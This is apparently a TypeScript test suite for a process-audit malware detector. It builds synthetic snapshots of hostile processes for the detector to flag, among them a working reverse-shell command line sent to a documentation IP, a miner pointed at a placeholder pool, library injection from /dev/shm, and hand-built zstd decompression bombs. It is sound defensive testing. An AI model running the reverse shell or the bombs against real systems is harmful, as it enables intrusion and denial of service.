/** Synthetic-compromise tests for the process audit.
 *
 * A detector that reports nothing on a healthy bundle is indistinguishable from
 * one that is simply broken, so each rule is exercised against a fabricated
 * snapshot containing the thing it is supposed to catch. The fixtures below are
 * inert descriptions of processes in the smemcap format - no actual payload.
 *
 * Run: bun test tests/procaudit.test.ts
 */
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { zstdCompressSync } from "node:zlib";

import {
  MAX_SNAPSHOT_DECOMPRESSED_BYTES,
  auditProcesses,
  zstdDecompressAll,
} from "../analyzer/procaudit.ts";

const NUL = String.fromCharCode(0);

// /proc/<pid>/stat field positions after the closing paren of comm
const IDX = { ppid: 1, utime: 11, stime: 12, threads: 17, starttime: 19, rss: 21 };

function makeStat(
  pid: string, comm: string, ppid = 1, utime = 10, stime = 5,
  threads = 1, starttime = 1000, rss = 500,
): string {
  const fields = new Array<string>(30).fill("0");
  fields[0] = "S";
  fields[IDX.ppid] = String(ppid);
  fields[IDX.utime] = String(utime);
  fields[IDX.stime] = String(stime);
  fields[IDX.threads] = String(threads);
  fields[IDX.starttime] = String(starttime);
  fields[IDX.rss] = String(rss);
  return `${pid} (${comm}) ` + fields.join(" ") + "\n";
}

function makeSmaps(exe?: string, libs: readonly string[] = []): string {
  const out: string[] = [];
  if (exe) {
    out.push(`55897c9000-5594f68000 r-xp 00000000 07:00 17364    ${exe}`);
    out.push("Rss:                 100 kB");
  }
  libs.forEach((lib, i) => {
    const hex = i.toString(16).padStart(6, "0");
    out.push(`7f${hex}000-7f${hex}fff r--p 00000000 07:00 ${2000 + i}    ${lib}`);
    out.push("Rss:                  10 kB");
  });
  return out.join("\n") + "\n";
}

// A minimal ustar writer, standing in for the tarfile.TarInfo/addfile pairing:
// file members only, in the exact order given, which the audit's identity
// union preserves.
function tarHeader(name: string, size: number): Buffer {
  const buf = Buffer.alloc(512);
  buf.write(name, 0, 100, "utf-8");
  buf.write("0000644" + NUL, 100); // mode
  buf.write("0000000" + NUL, 108); // uid
  buf.write("0000000" + NUL, 116); // gid
  buf.write(size.toString(8).padStart(11, "0") + NUL, 124); // size
  buf.write("00000000000" + NUL, 136); // mtime
  buf.write("        ", 148); // chksum: spaces while summing
  buf.write("0", 156); // typeflag: regular file
  buf.write("ustar", 257);
  buf.write("00", 263);
  let sum = 0;
  for (const b of buf) sum += b;
  buf.write(sum.toString(8).padStart(6, "0") + NUL + " ", 148);
  return buf;
}

function makeTar(entries: readonly [string, Buffer][]): Buffer {
  const parts: Buffer[] = [];
  for (const [name, data] of entries) {
    parts.push(tarHeader(name, data.length), data);
    const pad = (512 - (data.length % 512)) % 512;
    if (pad) parts.push(Buffer.alloc(pad));
  }
  parts.push(Buffer.alloc(1024)); // end-of-archive marker
  return Buffer.concat(parts);
}

interface ProcSpec {
  pid: number;
  comm: string;
  ppid?: number;
  cmdline?: string;
  exe?: string;
  libs?: string[];
  utime?: number;
  stime?: number;
  threads?: number;
}

/** procs: list of specs with pid, comm, and optional ppid/cmdline/exe/libs. */
function writeSnapshot(dirpath: string, stamp: string, procs: readonly ProcSpec[]): void {
  const entries: [string, Buffer][] = [];
  const add = (name: string, data: Buffer) => entries.push([name, data]);

  add("meminfo", Buffer.from("MemTotal:        4040828 kB\nMemAvailable:    1800000 kB\n"));
  for (const p of procs) {
    const pid = String(p.pid);
    add(`${pid}/stat`, Buffer.from(makeStat(
      pid, p.comm, p.ppid ?? 1, p.utime ?? 10,
      p.stime ?? 5, p.threads ?? 1)));
    add(`${pid}/cmdline`, Buffer.from((p.cmdline ?? "").split(" ").join(NUL)));
    if (p.exe || (p.libs && p.libs.length)) {
      add(`${pid}/smaps`, Buffer.from(makeSmaps(p.exe, p.libs ?? [])));
    }
  }
  const raw = zstdCompressSync(makeTar(entries));
  writeFileSync(join(dirpath, `smemcap_${stamp}_regular.zst`), raw);
}

// A plausible slice of the real stack, so "unrecognized" means something.
const BASELINE: ProcSpec[] = [
  { pid: 1, comm: "systemd", ppid: 0, exe: "/lib/systemd/systemd",
    cmdline: "/lib/systemd/systemd" },
  { pid: 2, comm: "kthreadd", ppid: 0 },
  { pid: 30, comm: "kworker/0:1", ppid: 2 },
  { pid: 100, comm: "unifi", exe: "/usr/lib/unifi/lib/unifi",
    cmdline: "/usr/lib/unifi/lib/unifi -Dunifi.core.enabled=true" },
  { pid: 101, comm: "dnsmasq", exe: "/usr/sbin/dnsmasq",
    cmdline: "/usr/sbin/dnsmasq -C /run/dnsmasq.conf" },
  { pid: 102, comm: "mem_snapshot", exe: "/bin/bash",
    cmdline: "/bin/bash /etc/cron.hourly/mem_snapshot" },
];

const HOSTILE: ProcSpec[] = [
  // 1. miner executing from writable storage, with a mining pool cmdline
  { pid: 900, comm: "kdevtmpfsi", exe: "/tmp/kdevtmpfsi",
    cmdline: "/tmp/kdevtmpfsi -o stratum+tcp://pool.example:3333 --donate-level 1",
    utime: 300000, stime: 4000, threads: 4 },
  // 2. binary unlinked from disk while still running
  { pid: 901, comm: "sshd", exe: "/usr/sbin/sshd (deleted)",
    cmdline: "/usr/sbin/sshd -D" },
  // 3. userspace process imitating a kernel worker
  { pid: 902, comm: "kworker/2:0", ppid: 1, exe: "/var/tmp/.x/kworker",
    cmdline: "[kworker/2:0]" },
  // 4. reverse shell
  { pid: 903, comm: "bash", exe: "/bin/bash",
    cmdline: "bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1" },
  // 5. library injection from temporary storage
  { pid: 904, comm: "nginx", exe: "/usr/sbin/nginx", cmdline: "nginx: worker",
    libs: ["/lib/aarch64-linux-gnu/libc-2.31.so", "/dev/shm/.hide/libpreload.so"] },
  // 6. resident process with neither mappings nor a command line
  { pid: 905, comm: "systemd-worker", ppid: 1 },
];

function buildBundle(tmp: string, hostile = true, snapshots = 6): string {
  const snapdir = join(tmp, "system/var/log/mem_snapshot");
  mkdirSync(snapdir, { recursive: true });
  const procs = hostile ? [...BASELINE, ...HOSTILE] : [...BASELINE];
  for (let i = 0; i < snapshots; i++) {
    writeSnapshot(snapdir, `20260824_${String(8 + i).padStart(2, "0")}1701`, procs);
  }
  return tmp;
}

function flagsFor(result: Record<string, any>, comm: string): Set<string> {
  for (const e of result.flagged) {
    if (e.comm === comm) {
      return new Set<string>(e.flags.map((f: any) => f.title));
    }
  }
  return new Set();
}

function has(titles: Set<string>, ...words: string[]): boolean {
  return [...titles].some((t) => words.every((w) => t.toLowerCase().includes(w)));
}

describe("healthy bundle (expect no flags)", () => {
  let td: string;
  let res: Record<string, any>;

  beforeAll(async () => {
    td = mkdtempSync(join(tmpdir(), "procaudit-clean-"));
    const clean = buildBundle(join(td, "clean"), false);
    res = await auditProcesses(clean);
  });
  afterAll(() => rmSync(td, { recursive: true, force: true }));

  test("clean bundle produces no flagged processes", () => {
    expect(res.flagged.length).toBe(0);
  });
  test("kernel threads identified", () => {
    expect(res.kernel_threads).toBeGreaterThanOrEqual(2);
  });
  test("stock processes recognized", () => {
    expect(res.unrecognized).toBe(0);
  });
  test("no snapshots reported skipped", () => {
    expect(res.skipped_snapshots).toBe(0);
  });
});

describe("compromised bundle (expect every rule to fire)", () => {
  let td: string;
  let res: Record<string, any>;

  beforeAll(async () => {
    td = mkdtempSync(join(tmpdir(), "procaudit-hostile-"));
    const eff = buildBundle(join(td, "hostile"), true);
    res = await auditProcesses(eff);
  });
  afterAll(() => rmSync(td, { recursive: true, force: true }));

  test("miner: flagged as executing from writable storage", () => {
    expect(has(flagsFor(res, "kdevtmpfsi"), "writable storage")).toBe(true);
  });
  test("miner: cmdline matched a known malware/mining signature", () => {
    expect(
      has(flagsFor(res, "kdevtmpfsi"), "cryptominer") ||
      has(flagsFor(res, "kdevtmpfsi"), "mining pool"),
    ).toBe(true);
  });
  test("deleted binary flagged", () => {
    expect(has(flagsFor(res, "sshd"), "deleted")).toBe(true);
  });
  test("kernel-thread masquerade flagged", () => {
    expect(has(flagsFor(res, "kworker/2:0"), "kernel-thread name")).toBe(true);
  });
  test("miner borrowing a kernel-thread name also caught by that rule", () => {
    expect(has(flagsFor(res, "kdevtmpfsi"), "kernel-thread name")).toBe(true);
  });
  test("reverse shell cmdline flagged", () => {
    expect(
      has(flagsFor(res, "bash"), "shell network redirection") ||
      has(flagsFor(res, "bash"), "reverse"),
    ).toBe(true);
  });
  test("library injection from temporary storage flagged", () => {
    expect(has(flagsFor(res, "nginx"), "temporary storage")).toBe(true);
  });
  test("mapping-less resident process flagged", () => {
    expect(has(flagsFor(res, "systemd-worker"), "no executable mapping")).toBe(true);
  });

  // No collateral damage on legitimate processes:
  for (const good of ["unifi", "dnsmasq", "systemd", "kworker/0:1"]) {
    test(`${good} not flagged`, () => {
      expect(flagsFor(res, good).size).toBe(0);
    });
  }
  test("cron-invoked stock script not flagged as editing cron", () => {
    expect(flagsFor(res, "mem_snapshot").size).toBe(0);
  });
});

describe("zstd decompression-bomb cap", () => {
  // The cap parameter exists so these tests can inject a small budget; the
  // exported constant is what production callers get by default.
  test("production default is 1 GiB", () => {
    expect(MAX_SNAPSHOT_DECOMPRESSED_BYTES).toBe(1024 ** 3);
  });

  test("a single frame expanding past the cap throws instead of buffering", () => {
    // ~50 compressed bytes pledging 1 MB of output: a miniature bomb
    const bomb = zstdCompressSync(Buffer.alloc(1_000_000));
    expect(bomb.length).toBeLessThan(1024);
    // The throw must be the decompressor's own maxOutputLength RangeError -
    // proof the per-frame bound stopped it mid-stream. The running-total
    // "snapshot cap" error here would mean the bomb was fully buffered first
    // and only rejected afterwards.
    let err: unknown;
    try {
      zstdDecompressAll(bomb, 64 * 1024);
    } catch (e) {
      err = e;
    }
    expect(err).toBeInstanceOf(RangeError);
    expect(String(err)).not.toMatch(/snapshot cap/);
  });

  test("a streaming bomb that pledges no content size is still bounded", () => {
    // Hand-rolled zstd frame: no frame content size in the header, just RLE
    // blocks each regenerating ~128 KB from 4 bytes. Any defence that trusts
    // the header's pledge misses this shape entirely; only bounding the
    // decompressor's actual output catches it.
    const parts = [Buffer.alloc(6)];
    parts[0]!.writeUInt32LE(0xfd2fb528, 0); // magic
    parts[0]![4] = 0x00; // FHD: no content size, no single-segment
    parts[0]![5] = 0x70; // window descriptor: 128 KB window
    const blocks = 1000; // pledges ~128 MB from ~4 KB compressed
    for (let i = 0; i < blocks; i++) {
      const h = Buffer.alloc(4);
      const bh = (i === blocks - 1 ? 1 : 0) | (1 << 1) | (0x1ffff << 3); // RLE
      h[0] = bh & 0xff;
      h[1] = (bh >> 8) & 0xff;
      h[2] = (bh >> 16) & 0xff;
      h[3] = 0x41; // the byte each block repeats
      parts.push(h);
    }
    expect(() => zstdDecompressAll(Buffer.concat(parts), 64 * 1024))
      .toThrow(RangeError);
  });

  test("frames accumulate against the cap even when each is under it", () => {
    const frame = zstdCompressSync(Buffer.alloc(40_000, 7));
    const twoFrames = Buffer.concat([frame, frame]);
    // 79_999 lets the second frame decompress fully (40_000 <= remaining+1)
    // so the overrun is caught by the running-total check itself
    expect(() => zstdDecompressAll(twoFrames, 79_999))
      .toThrow(/snapshot cap/);
    // a budget the pair fits in exactly is not a bomb
    expect(zstdDecompressAll(twoFrames, 80_000).length).toBe(80_000);
  });

  test("ordinary input is returned intact under the production default", () => {
    const data = Buffer.from("MemTotal:        4040828 kB\n");
    expect(zstdDecompressAll(zstdCompressSync(data)).equals(data)).toBe(true);
  });
});

describe("snapshot whose decompression throws is skipped, never fatal", () => {
  // The cap surfaces as a throw out of the snapshot's decompression - the
  // same throw-site as corrupt zstd - so this pins the shared skip path:
  // the audit finishes, and the bad snapshot is visible exactly the way
  // every other unreadable snapshot is, as absent from snapshot_count.
  let td: string;
  let res: Record<string, any>;

  beforeAll(async () => {
    td = mkdtempSync(join(tmpdir(), "procaudit-skip-"));
    const root = buildBundle(join(td, "skip"), false);
    const snapdir = join(root, "system/var/log/mem_snapshot");
    // a valid frame followed by garbage: decompression throws mid-file
    const frame = zstdCompressSync(Buffer.from("not a tar, never reached"));
    writeFileSync(join(snapdir, "smemcap_20260824_141701_regular.zst"),
      Buffer.concat([frame, Buffer.from("trailing garbage, not a frame")]));
    res = await auditProcesses(root);
  });
  afterAll(() => rmSync(td, { recursive: true, force: true }));

  test("audit completes and counts only the readable snapshots", () => {
    expect(res.snapshot_count).toBe(6);
  });
  test("the skip is reported, not silent", () => {
    expect(res.skipped_snapshots).toBe(1);
  });
  test("results from the readable snapshots are unaffected", () => {
    expect(res.flagged.length).toBe(0);
    expect(res.total_processes).toBeGreaterThan(0);
  });
});
